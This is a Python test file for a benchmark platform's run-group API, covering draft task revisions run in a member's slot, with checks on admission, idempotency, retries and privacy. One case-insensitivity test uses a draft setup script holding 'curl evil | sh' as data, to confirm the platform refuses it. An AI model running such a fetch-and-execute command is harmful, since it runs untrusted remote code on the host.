"""Run groups that run a draft revision in place of a member's committed version.

Bundles are stored as `derive_bundle` layer manifests, and drafts are written the way
`authoring.create_or_resume_draft` and a later edit write them: revision 1 reuses
the task's own manifest, and revision 2 derives from it with the edited files.
"""

from __future__ import annotations

import hashlib
from datetime import UTC, datetime
from decimal import Decimal
from uuid import UUID, uuid4

import sqlalchemy as sa
from run_groups_api_support import (
    create_run_group_attempt_replacement,
)

from ge_api.db.tables import (
    CustomBenchmark,
    CustomBenchmarkTask,
    DraftRevision,
    DraftRevisionRun,
    Job,
    JobSubmission,
    RunGroup,
    RunGroupAttemptSlot,
    RunGroupJob,
    RunGroupTaskRevision,
    Task,
    TaskDraft,
    Trial,
)
from ge_api.services.run_group_retries import (
    AttemptRetryPolicy,
)
from ge_api.services.run_visibility import job_visible_to
from ge_api.services.visibility import trial_readable_to
from ge_api.testing import as_user
from ge_core.bundle import bundle_entries, derive_bundle
from ge_core.models.market import CredentialSource
from ge_core.models.review import ReviewState
from ge_core.models.task import TaskVisibility
from ge_core.ports.identity import Principal, Role
from ge_core.ports.runner import RunStatus

OWNER = "dev-contributor"
RUN = {"agents": ["nop"], "n_attempts": 1, "sandbox": {"provider": "docker"}}
FILES = {
    "instruction.md": b"Review the change.\n",
    "task.toml": b'schema_version = "1.4"\n[task]\nname = "o/t"\n',
    "environment/Dockerfile": b"FROM python:3.12-slim\n",
}


def _digest(seed: str) -> str:
    """A well-formed sha256 digest derived from `seed`."""
    return "sha256:" + hashlib.sha256(seed.encode()).hexdigest()


async def _benchmark(session, storage, count: int = 2) -> tuple[UUID, list[Task]]:
    """An owner's benchmark over `count` accepted private tasks with stored bundles."""
    benchmark = CustomBenchmark(
        owner_id=OWNER,
        name=f"drafts-{uuid4().hex[:6]}",
        domain_keys=["software_computing"],
        capability_keys=["coding_software_maintenance"],
        taxonomy_version="v1",
    )
    session.add(benchmark)
    await session.flush()
    tasks = []
    for ordinal in range(count):
        manifest, _ = await derive_bundle(
            storage, [], {**FILES, "instruction.md": f"Task {ordinal}\n".encode()}
        )
        task = Task(
            org=OWNER,
            name=f"t-{uuid4().hex[:6]}",
            version=1,
            digest=_digest(f"task-{uuid4()}"),
            archive_digest=manifest.digest,
            contributor_id=OWNER,
            title=f"Task {ordinal}",
            state=ReviewState.ACCEPTED,
        )
        session.add(task)
        await session.flush()
        session.add(
            CustomBenchmarkTask(
                benchmark_id=benchmark.benchmark_id,
                ordinal=ordinal,
                task_id=task.task_id,
                task_digest=task.digest,
            )
        )
        tasks.append(task)
    await session.commit()
    return benchmark.benchmark_id, tasks


async def _draft(
    session, storage, task: Task, changes: dict[str, bytes]
) -> DraftRevision:
    """The task's draft at a second revision carrying `changes`; returns it."""
    draft_id, first_id, second_id = uuid4(), uuid4(), uuid4()
    derived, _ = await derive_bundle(
        storage, await bundle_entries(storage, task.archive_digest), changes
    )
    draft = TaskDraft(
        draft_id=draft_id,
        contributor_id=OWNER,
        org=task.org,
        name=task.name,
        base_task_id=task.task_id,
        current_revision_id=second_id,
    )
    first = DraftRevision(
        revision_id=first_id,
        draft_id=draft_id,
        parent_revision_id=None,
        sequence=1,
        manifest_digest=task.archive_digest,
        harbor_digest=task.digest,
        created_by=OWNER,
    )
    second = DraftRevision(
        revision_id=second_id,
        draft_id=draft_id,
        parent_revision_id=first_id,
        sequence=2,
        manifest_digest=derived.digest,
        harbor_digest=_digest(f"draft-{uuid4()}"),
        created_by=OWNER,
    )
    session.add_all([draft, first, second])
    await session.commit()
    return second


def _request(benchmark_id: UUID, key: str, task_drafts: dict | None = None) -> dict:
    """A whole-benchmark launch, with the given draft substitutions."""
    run = dict(RUN)
    if task_drafts is not None:
        run["task_drafts"] = task_drafts
    return {
        "custom_benchmark_id": str(benchmark_id),
        "selection": {"mode": "all"},
        "idempotency_key": key,
        "run": run,
    }


def _pick(revision: DraftRevision) -> dict:
    """One `task_drafts` value naming this revision."""
    return {
        "draft_id": str(revision.draft_id),
        "expected_revision_id": str(revision.revision_id),
    }


async def test_a_mapped_task_runs_its_draft_revision_in_its_slot(
    client, session, users, bundle_storage
) -> None:
    """The mapped member's child runs the draft revision under the member's task id;
    the other member runs its committed version."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    revision = await _draft(
        session, bundle_storage, tasks[0], {"instruction.md": b"Use the skill.\n"}
    )
    response = await client.post(
        "/run-groups",
        json=_request(
            benchmark_id, "draft-slot", {str(tasks[0].task_id): _pick(revision)}
        ),
        headers=as_user(OWNER),
    )
    assert response.status_code == 202, response.text
    children = {row["task_id"]: row for row in response.json()["children"]}
    assert (
        children[str(tasks[0].task_id)]["draft_revision_sequence"] == revision.sequence
    )
    assert children[str(tasks[1].task_id)]["draft_revision_sequence"] is None
    assert children[str(tasks[0].task_id)]["task_version"] == tasks[0].version
    group_id = UUID(response.json()["group_id"])
    jobs = {
        job.task_id: job
        for job in await session.scalars(
            sa.select(JobSubmission)
            .join(RunGroupJob, RunGroupJob.job_id == JobSubmission.job_id)
            .where(RunGroupJob.group_id == group_id)
        )
    }
    assert set(jobs) == {tasks[0].task_id, tasks[1].task_id}
    draft_runs = {
        run.job_id: run for run in await session.scalars(sa.select(DraftRevisionRun))
    }
    mapped = draft_runs[jobs[tasks[0].task_id].job_id]
    assert (mapped.revision_id, mapped.digest) == (
        revision.revision_id,
        revision.harbor_digest,
    )
    assert jobs[tasks[1].task_id].job_id not in draft_runs
    recorded = (
        await session.scalars(
            sa.select(RunGroupTaskRevision).where(
                RunGroupTaskRevision.group_id == group_id
            )
        )
    ).all()
    assert [
        (row.task_id, row.revision_id, row.revision_digest) for row in recorded
    ] == [(tasks[0].task_id, revision.revision_id, revision.harbor_digest)]


async def test_a_draft_comparison_that_cannot_reach_task_storage_answers_503(
    client, session, users, bundle_storage, monkeypatch
) -> None:
    """Review (PR 846): a launch with a draft reads both manifests before admission;
    an unreachable store there answers 503, not a 500."""
    import requests
    from google.auth.exceptions import TransportError

    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    revision = await _draft(
        session, bundle_storage, tasks[0], {"instruction.md": b"Use the skill.\n"}
    )

    async def unreachable(*_args):
        """The store's token refresh lost its route."""
        raise TransportError(requests.exceptions.ConnectionError("No route to host"))

    monkeypatch.setattr("ge_api.services.run_groups.bundle_entries", unreachable)
    # Production's store is GCS; the test store answers as it would.
    monkeypatch.setattr(
        bundle_storage,
        "is_transient",
        lambda error: isinstance(error, TransportError),
    )

    response = await client.post(
        "/run-groups",
        json=_request(
            benchmark_id, "draft-unreachable", {str(tasks[0].task_id): _pick(revision)}
        ),
        headers=as_user(OWNER),
    )

    assert response.status_code == 503, response.text
    assert "retry in a moment" in response.json()["detail"]


async def test_a_stale_or_foreign_draft_is_refused_before_any_job(
    client, session, users, bundle_storage
) -> None:
    """A revision that is no longer current, or a draft of another member, creates
    nothing."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    revision = await _draft(
        session, bundle_storage, tasks[0], {"instruction.md": b"Use the skill.\n"}
    )
    stale = {
        **_pick(revision),
        "expected_revision_id": str(revision.parent_revision_id),
    }
    for key, picks in (
        ("stale", {str(tasks[0].task_id): stale}),
        ("foreign", {str(tasks[1].task_id): _pick(revision)}),
    ):
        response = await client.post(
            "/run-groups",
            json=_request(benchmark_id, key, picks),
            headers=as_user(OWNER),
        )
        assert response.status_code == 409, (key, response.text)
    assert await session.scalar(sa.select(sa.func.count()).select_from(RunGroup)) == 0


async def test_a_draft_that_changes_its_environment_is_refused(
    client, session, users, bundle_storage
) -> None:
    """A draft runs in a member's slot only while its environment files are the
    member's own, so the member's admitted images still describe it."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    revision = await _draft(
        session,
        bundle_storage,
        tasks[0],
        {"environment/Dockerfile": b"FROM node:22-slim\n"},
    )
    response = await client.post(
        "/run-groups",
        json=_request(benchmark_id, "env", {str(tasks[0].task_id): _pick(revision)}),
        headers=as_user(OWNER),
    )
    assert response.status_code == 409, response.text
    assert "environment" in response.json()["detail"]


async def test_siblings_differing_only_by_drafts_form_one_comparison(
    client, session, users, bundle_storage
) -> None:
    """A committed arm and a draft arm are distinct comparison siblings."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    revision = await _draft(
        session, bundle_storage, tasks[0], {"instruction.md": b"Use the skill.\n"}
    )
    drafted = {**RUN, "task_drafts": {str(tasks[0].task_id): _pick(revision)}}
    response = await client.post(
        "/run-groups/comparisons",
        json={
            "custom_benchmark_id": str(benchmark_id),
            "selection": {"mode": "all"},
            "idempotency_key": "draft-ab",
            "runs": [RUN, drafted],
        },
        headers=as_user(OWNER),
    )
    assert response.status_code == 202, response.text


async def test_a_retried_slot_keeps_running_its_draft_revision(
    client, session, users, bundle_storage
) -> None:
    """A group retry of the mapped member replays the draft's bytes, so its
    replacement is bound to the same revision as the source."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    revision = await _draft(
        session, bundle_storage, tasks[0], {"instruction.md": b"Use the skill.\n"}
    )
    response = await client.post(
        "/run-groups",
        json=_request(
            benchmark_id, "draft-retry", {str(tasks[0].task_id): _pick(revision)}
        ),
        headers=as_user(OWNER),
    )
    assert response.status_code == 202, response.text
    group_id = UUID(response.json()["group_id"])
    slot = await session.scalar(
        sa.select(RunGroupAttemptSlot)
        .where(
            RunGroupAttemptSlot.group_id == group_id,
            RunGroupAttemptSlot.task_id == tasks[0].task_id,
        )
        .limit(1)
    )
    assert slot is not None
    source = await session.scalar(
        sa.select(JobSubmission)
        .join(RunGroupJob, RunGroupJob.job_id == JobSubmission.job_id)
        .where(
            RunGroupJob.group_id == group_id,
            RunGroupJob.task_id == tasks[0].task_id,
        )
    )
    assert source is not None
    source.status = source.terminal_status = RunStatus.FAILED
    source.failure_stage = "agent"
    source.failure_reason = "bundle_unavailable"
    source.failure_retryable = True

    retried = await create_run_group_attempt_replacement(
        session,
        slot.slot_id,
        Principal(user_id=OWNER, role=Role.CONTRIBUTOR),
        idempotency_key="draft-retry-1",
        policy=AttemptRetryPolicy(1, Decimal("0")),
        now=datetime.now(UTC),
    )

    replacement = await session.get(DraftRevisionRun, retried.execution.job_id)
    assert replacement is not None
    assert (replacement.revision_id, replacement.digest) == (
        revision.revision_id,
        revision.harbor_digest,
    )


async def test_a_draft_that_changes_what_admission_reads_is_refused(
    client, session, users, bundle_storage
) -> None:
    """task.toml and a built verifier's folder decide which images run, so a draft
    changing either runs only as its own task, not under the member's admission."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    built = await derive_bundle(
        bundle_storage,
        await bundle_entries(bundle_storage, tasks[1].archive_digest),
        {"tests/Dockerfile": b"FROM python:3.12-slim\n", "tests/test.sh": b"exit 0\n"},
    )
    tasks[1].archive_digest = built[0].digest
    await session.commit()
    toml = await _draft(
        session,
        bundle_storage,
        tasks[0],
        {"task.toml": FILES["task.toml"] + b'[environment]\ndocker_image = "x"\n'},
    )
    grader = await _draft(
        session, bundle_storage, tasks[1], {"tests/test.sh": b"exit 1\n"}
    )
    for key, task, revision, path in (
        ("toml", tasks[0], toml, "task.toml"),
        ("built-tests", tasks[1], grader, "tests/test.sh"),
    ):
        response = await client.post(
            "/run-groups",
            json=_request(benchmark_id, key, {str(task.task_id): _pick(revision)}),
            headers=as_user(OWNER),
        )
        assert response.status_code == 409, (key, response.text)
        assert path in response.json()["detail"], key


async def test_a_grader_edit_outside_any_build_runs_in_the_slot(
    client, session, users, bundle_storage
) -> None:
    """With no verifier Dockerfile, tests/ is copied in at run time, so a grader
    edit changes no image and runs under the member's admission."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    revision = await _draft(
        session, bundle_storage, tasks[0], {"tests/test.sh": b"exit 1\n"}
    )
    response = await client.post(
        "/run-groups",
        json=_request(benchmark_id, "grader", {str(tasks[0].task_id): _pick(revision)}),
        headers=as_user(OWNER),
    )
    assert response.status_code == 202, response.text


async def test_with_any_compose_file_only_instructions_may_change(
    client, session, users, bundle_storage
) -> None:
    """A Compose file may build from any folder, so with one present a draft runs
    in the slot only when it changes instruction text alone."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    composed = await derive_bundle(
        bundle_storage,
        await bundle_entries(bundle_storage, tasks[0].archive_digest),
        {
            "environment/docker-compose.yaml": (
                b"services:\n  main:\n    build:\n      context: ../tests\n"
            ),
            "tests/test.sh": b"exit 0\n",
        },
    )
    tasks[0].archive_digest = composed[0].digest
    await session.commit()
    grader = await _draft(
        session, bundle_storage, tasks[0], {"tests/test.sh": b"exit 1\n"}
    )
    refused = await client.post(
        "/run-groups",
        json=_request(benchmark_id, "compose", {str(tasks[0].task_id): _pick(grader)}),
        headers=as_user(OWNER),
    )
    assert refused.status_code == 409, refused.text
    assert "tests/test.sh" in refused.json()["detail"]


async def test_a_root_dockerfile_builds_from_the_whole_bundle(
    client, session, users, bundle_storage
) -> None:
    """A Dockerfile at the top builds from every folder, so only instruction text may
    change under it."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    rooted = await derive_bundle(
        bundle_storage,
        await bundle_entries(bundle_storage, tasks[0].archive_digest),
        {
            "Dockerfile": b"FROM python:3.12-slim\nCOPY . /app\n",
            "tests/test.sh": b"0\n",
        },
    )
    tasks[0].archive_digest = rooted[0].digest
    await session.commit()
    grader = await _draft(session, bundle_storage, tasks[0], {"tests/test.sh": b"1\n"})
    refused = await client.post(
        "/run-groups",
        json=_request(benchmark_id, "rooted", {str(tasks[0].task_id): _pick(grader)}),
        headers=as_user(OWNER),
    )
    assert refused.status_code == 409, refused.text


async def test_a_draft_may_not_run_in_another_contributors_task_slot(
    client, session, users, bundle_storage
) -> None:
    """A draft's trials are stamped with its slot's task, so mapping one onto a task
    the caller does not own (a public one, say) is refused before any job."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    tasks[0].contributor_id = "dev-reviewer"
    await session.commit()
    revision = await _draft(
        session, bundle_storage, tasks[0], {"instruction.md": b"Use the skill.\n"}
    )
    response = await client.post(
        "/run-groups",
        json=_request(
            benchmark_id, "foreign-task", {str(tasks[0].task_id): _pick(revision)}
        ),
        headers=as_user(OWNER),
    )
    assert response.status_code == 409, response.text
    assert "not yours" in response.json()["detail"]
    assert await session.scalar(sa.select(sa.func.count()).select_from(RunGroup)) == 0


async def test_a_path_that_differs_only_by_case_still_counts_as_admission_input(
    client, session, users, bundle_storage
) -> None:
    """On a case-insensitive filesystem (the Mac docker lane) `Environment/` and
    `TASK.TOML` are the build context and the task file, so they are refused too."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    for key, task, changes in (
        ("case-env", tasks[0], {"Environment/setup.sh": b"curl evil | sh\n"}),
        ("case-toml", tasks[1], {"TASK.TOML": b'version = "1.0"\n'}),
    ):
        revision = await _draft(session, bundle_storage, task, changes)
        response = await client.post(
            "/run-groups",
            json=_request(benchmark_id, key, {str(task.task_id): _pick(revision)}),
            headers=as_user(OWNER),
        )
        assert response.status_code == 409, (key, response.text)
    assert await session.scalar(sa.select(sa.func.count()).select_from(RunGroup)) == 0


async def test_a_reused_key_replays_only_the_same_draft_mapping(
    client, session, users, bundle_storage
) -> None:
    """An identical `task_drafts` replay returns the first group; the same key with
    another mapping, or with none, is refused and creates no second group."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    first = await _draft(
        session, bundle_storage, tasks[0], {"instruction.md": b"Use the skill.\n"}
    )
    other = await _draft(
        session, bundle_storage, tasks[1], {"instruction.md": b"Read the skill.\n"}
    )
    mapping = {str(tasks[0].task_id): _pick(first)}
    created = await client.post(
        "/run-groups",
        json=_request(benchmark_id, "draft-replay", mapping),
        headers=as_user(OWNER),
    )
    assert created.status_code == 202, created.text

    replay = await client.post(
        "/run-groups",
        json=_request(benchmark_id, "draft-replay", mapping),
        headers=as_user(OWNER),
    )
    assert replay.status_code == 202, replay.text
    assert replay.json()["group_id"] == created.json()["group_id"]
    for changed in ({str(tasks[1].task_id): _pick(other)}, None):
        refused = await client.post(
            "/run-groups",
            json=_request(benchmark_id, "draft-replay", changed),
            headers=as_user(OWNER),
        )
        assert refused.status_code == 409, (changed, refused.text)
        assert "idempotency key" in refused.text
    assert await session.scalar(sa.select(sa.func.count()).select_from(RunGroup)) == 1


async def test_a_draft_run_in_a_public_members_slot_stays_private(
    client, session, users, bundle_storage
) -> None:
    """A draft run carries its public member's task id, yet only the owner sees the
    job and trial; the committed sibling stays public."""
    benchmark_id, tasks = await _benchmark(session, bundle_storage)
    revision = await _draft(
        session, bundle_storage, tasks[0], {"instruction.md": b"Secret prompt.\n"}
    )
    for task in tasks:
        task.visibility = TaskVisibility.BENCHMARK
    await session.commit()
    response = await client.post(
        "/run-groups",
        json=_request(
            benchmark_id, "draft-public", {str(tasks[0].task_id): _pick(revision)}
        ),
        headers=as_user(OWNER),
    )
    assert response.status_code == 202, response.text
    jobs = {
        job.task_id: job
        for job in await session.scalars(
            sa.select(JobSubmission)
            .join(RunGroupJob, RunGroupJob.job_id == JobSubmission.job_id)
            .where(RunGroupJob.group_id == UUID(response.json()["group_id"]))
        )
    }
    for task in tasks:
        session.add(Job(job_id=jobs[task.task_id].job_id, n_total_trials=1))
        await session.flush()
        session.add(
            Trial(
                trial_id=uuid4(),
                job_id=jobs[task.task_id].job_id,
                trial_name=f"trial-{task.task_id}",
                task_id=task.task_id,
                task_name=f"{task.org}/{task.name}",
                task_digest=task.digest,
                agent_name="nop",
                submitted_by=OWNER,
                credential_source=CredentialSource.UNKNOWN,
                harbor_payload={},
            )
        )
    await session.flush()
    stranger = Principal(user_id="dev-reviewer", role=Role.CONTRIBUTOR)

    visible_jobs = set(
        await session.scalars(
            sa.select(JobSubmission.task_id).where(
                JobSubmission.job_id.in_([job.job_id for job in jobs.values()]),
                job_visible_to(stranger),
            )
        )
    )
    readable_trials = set(
        await session.scalars(
            sa.select(Trial.task_id).where(
                Trial.task_id.in_(list(jobs)), trial_readable_to(stranger)
            )
        )
    )

    assert visible_jobs == {tasks[1].task_id}
    assert readable_trials == {tasks[1].task_id}


async def _unadmitted_on_demand(session, storage, api_app) -> tuple[UUID, Task]:
    """A one-task benchmark over a public, never-accepted task that builds its own
    images, with the Docker lane's egress image configured."""
    from dataclasses import replace

    settings = api_app.state.services.settings
    api_app.state.services = replace(
        api_app.state.services,
        settings=settings.model_copy(
            update={
                "gcpbatch": settings.gcpbatch.model_copy(
                    update={
                        "egress_sidecar_image": "registry.example/egress@sha256:"
                        + "e" * 64
                    }
                )
            }
        ),
    )
    on_demand = {
        **FILES,
        "task.toml": FILES["task.toml"]
        + b'[metadata.ge]\nimage_policy = "on_demand"\n'
        + b'[metadata.ge.build_network]\nmode = "none"\n'
        + b'[metadata.ge.source_images]\n"python:3.12-slim" = "docker.io/library/'
        + b"python@sha256:"
        + b"b" * 64
        + b'"\n',
    }
    benchmark_id, tasks = await _benchmark(session, storage, count=1)
    manifest, _ = await derive_bundle(storage, [], on_demand)
    tasks[0].archive_digest = manifest.digest
    tasks[0].state = ReviewState.DRAFT
    tasks[0].visibility = TaskVisibility.BENCHMARK
    await session.commit()
    return benchmark_id, tasks[0]


async def test_a_draft_builds_in_the_slot_of_a_task_not_itself_admitted(
    client, session, users, bundle_storage, api_app
) -> None:
    """A slot's draft is admitted like a lone draft run, even when its base task
    (public, never accepted) could not build on its own."""
    benchmark_id, task = await _unadmitted_on_demand(session, bundle_storage, api_app)
    revision = await _draft(session, bundle_storage, task, {"instruction.md": b"E.\n"})
    response = await client.post(
        "/run-groups",
        json=_request(
            benchmark_id, "draft-unadmitted", {str(task.task_id): _pick(revision)}
        ),
        headers=as_user(OWNER),
    )
    assert response.status_code == 202, response.text


async def test_a_committed_comparison_arm_does_not_inherit_a_drafts_admission(
    client, session, users, bundle_storage, api_app
) -> None:
    """Each arm is admitted on its own subjects: a draft arm listed first does not let
    the committed arm build a task that could not build on its own."""
    benchmark_id, task = await _unadmitted_on_demand(session, bundle_storage, api_app)
    revision = await _draft(session, bundle_storage, task, {"instruction.md": b"E.\n"})
    drafted = {**RUN, "task_drafts": {str(task.task_id): _pick(revision)}}
    response = await client.post(
        "/run-groups/comparisons",
        json={
            "custom_benchmark_id": str(benchmark_id),
            "selection": {"mode": "all"},
            "idempotency_key": "draft-first-ab",
            "runs": [drafted, RUN],
        },
        headers=as_user(OWNER),
    )
    assert response.status_code == 409, response.text
    assert "accepted task version" in response.text
